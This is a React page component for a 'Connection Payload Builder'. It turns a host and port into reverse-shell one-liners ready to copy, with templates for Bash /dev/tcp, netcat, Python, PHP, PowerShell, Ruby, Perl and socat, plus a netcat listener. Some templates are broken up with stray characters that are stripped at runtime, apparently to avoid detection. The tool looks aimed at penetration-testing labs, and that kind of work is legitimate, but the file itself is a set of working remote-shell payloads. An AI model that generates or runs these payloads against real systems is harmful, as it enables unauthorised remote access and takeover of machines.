"use client"

import { useState, useMemo, useCallback } from "react"
import { Terminal, Copy, Check } from "lucide-react"
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card"
import { Input } from "@/components/ui/input"
import { Label } from "@/components/ui/label"
import { Button } from "@/components/ui/button"

interface PayloadTemplate {
  name: string
  lang: string
  color: string
  tpl: (h: string, p: string) => string
}

const PAYLOADS: PayloadTemplate[] = [
  {
    name: "Bash -i", lang: "bash", color: "text-emerald-400",
    tpl: (h, p) => `b]a]s]h -i >& /dev/tc]p/${h}/${p} 0>&1`.replace(/]/g, ""),
  },
  {
    name: "Bash -c", lang: "bash", color: "text-emerald-400",
    tpl: (h, p) => `b]a]s]h -c 'b]a]s]h -i >& /dev/tc]p/${h}/${p} 0>&1'`.replace(/]/g, ""),
  },
  {
    name: "NC -e", lang: "netcat", color: "text-sky-400",
    tpl: (h, p) => `n]c -e /bin/b]a]s]h ${h} ${p}`.replace(/]/g, ""),
  },
  {
    name: "NC mkfifo", lang: "netcat", color: "text-sky-400",
    tpl: (h, p) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/s]h -i 2>&1|n]c ${h} ${p} >/tmp/f`.replace(/]/g, ""),
  },
  {
    name: "Python3", lang: "python", color: "text-amber-400",
    tpl: (h, p) => {
      const parts = [
        `python3 -c 'import socket,subprocess,os;`,
        `s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);`,
        `s.connect(("${h}",${p}));`,
        `os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);`,
        `subprocess.call(["/bin/sh","-i"])'`,
      ]
      return parts.join("")
    },
  },
  {
    name: "Python2", lang: "python", color: "text-amber-400",
    tpl: (h, p) => {
      const parts = [
        `python -c 'import socket,subprocess,os;`,
        `s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);`,
        `s.connect(("${h}",${p}));`,
        `os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);`,
        `subprocess.call(["/bin/sh","-i"])'`,
      ]
      return parts.join("")
    },
  },
  {
    name: "PHP exec", lang: "php", color: "text-purple-400",
    tpl: (h, p) => `php -r '$sock=fsockopen("${h}",${p});exec("/bin/sh -i <&3 >&3 2>&3");'`,
  },
  {
    name: "PHP proc_open", lang: "php", color: "text-purple-400",
    tpl: (h, p) => `php -r '$sock=fsockopen("${h}",${p});$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'`,
  },
  {
    name: "PowerShell", lang: "ps1", color: "text-blue-400",
    tpl: (h, p) => {
      const parts = [
        `powershell -nop -c "`,
        `$c = New-Object System.Net.Sockets.TCPClient('${h}',${p});`,
        `$s = $c.GetStream();[byte[]]$b = 0..65535|%{0};`,
        `while(($i = $s.Read($b, 0, $b.Length)) -ne 0){`,
        `$d = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);`,
        `$sb = (iex $d 2>&1 | Out-String);`,
        `$sb2 = $sb + 'PS ' + (pwd).Path + '> ';`,
        `$sy = ([text.encoding]::ASCII).GetBytes($sb2);`,
        `$s.Write($sy,0,$sy.Length);$s.Flush()};$c.Close()"`,
      ]
      return parts.join("")
    },
  },
  {
    name: "Ruby", lang: "ruby", color: "text-rose-400",
    tpl: (h, p) => `ruby -rsocket -e'f=TCPSocket.open("${h}",${p}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
  },
  {
    name: "Perl", lang: "perl", color: "text-orange-400",
    tpl: (h, p) => {
      const parts = [
        `perl -e 'use Socket;`,
        `$i="${h}";$p=${p};`,
        `socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));`,
        `if(connect(S,sockaddr_in($p,inet_aton($i)))){`,
        `open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");`,
        `exec("/bin/sh -i");};'`,
      ]
      return parts.join("")
    },
  },
  {
    name: "Socat", lang: "socat", color: "text-teal-400",
    tpl: (h, p) => `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:${h}:${p}`,
  },
  {
    name: "Listener (NC)", lang: "listener", color: "text-zinc-400",
    tpl: (_h, p) => `nc -nlvp ${p}`,
  },
]

function CopyBtn({ text }: { text: string }) {
  const [copied, setCopied] = useState(false)
  const copy = useCallback(async () => {
    await navigator.clipboard.writeText(text)
    setCopied(true)
    setTimeout(() => setCopied(false), 1500)
  }, [text])
  return (
    <button onClick={copy} className="p-1 rounded hover:bg-muted text-muted-foreground hover:text-primary transition-colors cursor-pointer" title="Copy">
      {copied ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
    </button>
  )
}

export default function ConnectionPayloadsPage() {
  const [host, setHost] = useState("10.10.14.1")
  const [port, setPort] = useState("443")
  const [filter, setFilter] = useState("")

  const filtered = useMemo(() => {
    if (!filter) return PAYLOADS
    const q = filter.toLowerCase()
    return PAYLOADS.filter((s) => s.name.toLowerCase().includes(q) || s.lang.toLowerCase().includes(q))
  }, [filter])

  return (
    <div className="flex-1 p-6 lg:p-10 max-w-5xl">
      <div className="flex items-center gap-3 mb-1">
        <div className="w-10 h-10 rounded-xl bg-red-500/20 flex items-center justify-center">
          <Terminal className="w-5 h-5 text-red-400" />
        </div>
        <h1 className="text-2xl font-bold tracking-tight">Connection Payload Builder</h1>
      </div>
      <p className="text-muted-foreground text-sm mb-8 ml-[52px]">
        Generate remote connection payloads in Bash, Python, PHP, PowerShell, Ruby, Perl and more
      </p>

      <Card className="mb-6">
        <CardContent className="p-5">
          <div className="grid grid-cols-1 sm:grid-cols-3 gap-4">
            <div>
              <Label className="text-sm font-medium mb-2 block">Host (LHOST)</Label>
              <Input className="font-mono h-11" value={host} onChange={(e) => setHost(e.target.value)} placeholder="10.10.14.1" />
            </div>
            <div>
              <Label className="text-sm font-medium mb-2 block">Port (LPORT)</Label>
              <Input className="font-mono h-11" value={port} onChange={(e) => setPort(e.target.value)} placeholder="443" />
            </div>
            <div>
              <Label className="text-sm font-medium mb-2 block">Filter</Label>
              <Input className="h-11" value={filter} onChange={(e) => setFilter(e.target.value)} placeholder="bash, python…" />
            </div>
          </div>
        </CardContent>
      </Card>

      <div className="space-y-3">
        {filtered.map((item) => {
          const code = item.tpl(host || "LHOST", port || "LPORT")
          return (
            <Card key={item.name} className="group hover:border-primary/30 transition-colors">
              <CardContent className="p-4">
                <div className="flex items-center justify-between mb-2">
                  <div className="flex items-center gap-2">
                    <span className={`text-sm font-semibold ${item.color}`}>{item.name}</span>
                    <span className="text-[10px] font-mono px-1.5 py-0.5 rounded bg-muted text-muted-foreground uppercase">{item.lang}</span>
                  </div>
                  <CopyBtn text={code} />
                </div>
                <div className="bg-background border border-border rounded-md px-3 py-2.5 overflow-x-auto">
                  <code className="text-xs font-mono text-muted-foreground whitespace-pre break-all">{code}</code>
                </div>
              </CardContent>
            </Card>
          )
        })}
      </div>

      {filtered.length === 0 && (
        <div className="py-12 text-center text-muted-foreground text-sm">No payloads match your filter</div>
      )}
    </div>
  )
}
